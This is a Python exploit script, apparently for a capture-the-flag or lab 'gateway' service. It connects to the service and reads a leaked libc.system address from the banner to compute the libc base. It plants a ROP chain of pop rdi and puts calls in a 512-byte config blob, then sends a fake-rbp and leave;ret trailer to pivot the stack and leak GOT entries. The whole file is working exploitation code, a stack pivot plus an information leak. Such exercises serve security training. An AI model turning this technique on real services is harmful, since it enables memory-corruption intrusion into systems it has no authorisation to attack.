import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk: break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

def leak_got():
    host, port = get_target()
    s = socket.socket()
    s.settimeout(3.0)
    s.connect((host, port))
    banner = recv_until(s, b'gateway> ').decode('latin1')
    m_sys = re.search(r'libc\.system @ (0x[0-9a-fA-F]+)', banner)
    system_addr = int(m_sys.group(1), 16)
    libc_base = system_addr - 0x50d70

    pop_rdi = libc_base + 0x2a3e5
    leave_ret = libc_base + 0x4da83
    puts_plt = 0x4010d0
    blob_addr = 0x4040a0

    fake_rbp = blob_addr + 0x108
    # Leak GOT from 0x404000 to 0x4040a0 (every 8 bytes)
    rop = [0]
    for addr in range(0x404000, 0x404050, 8):
        rop += [pop_rdi, addr, puts_plt]

    rop_bytes = b"".join(p64(x) for x in rop)
    blob_data = bytearray(512)
    blob_data[0x108:0x108+len(rop_bytes)] = rop_bytes

    s.sendall(b'config\n')
    recv_until(s, b'config> length (1..512): ')
    s.sendall(b'512\n')
    recv_until(s, b'raw bytes:\n')
    s.sendall(bytes(blob_data))
    recv_until(s, b'gateway> ')

    s.sendall(b'ping\n')
    recv_until(s, b'diagnostic message (line): ')
    s.sendall(b'probe\n')
    recv_until(s, b'send 24-byte diagnostic trailer:\n')

    trailer = p64(fake_rbp) + p64(leave_ret) + p64(0)
    s.sendall(trailer)

    recv_until(s, b'pipeline flushed.\n')
    data = b""
    try:
        while True:
            chunk = s.recv(1024)
            if not chunk: break
            data += chunk
    except:
        pass
    s.close()

    lines = data.split(b'\n')
    print("Leaked lines:")
    for i, line in enumerate(lines):
        addr = 0x404000 + i * 8
        val = line.ljust(8, b'\x00')[:8]
        u = struct.unpack('<Q', val)[0]
        off = u - libc_base if u > libc_base else 0
        print(f"GOT @ {hex(addr)}: {hex(u)} (libc offset: {hex(off)})")

if __name__ == '__main__':
    leak_got()
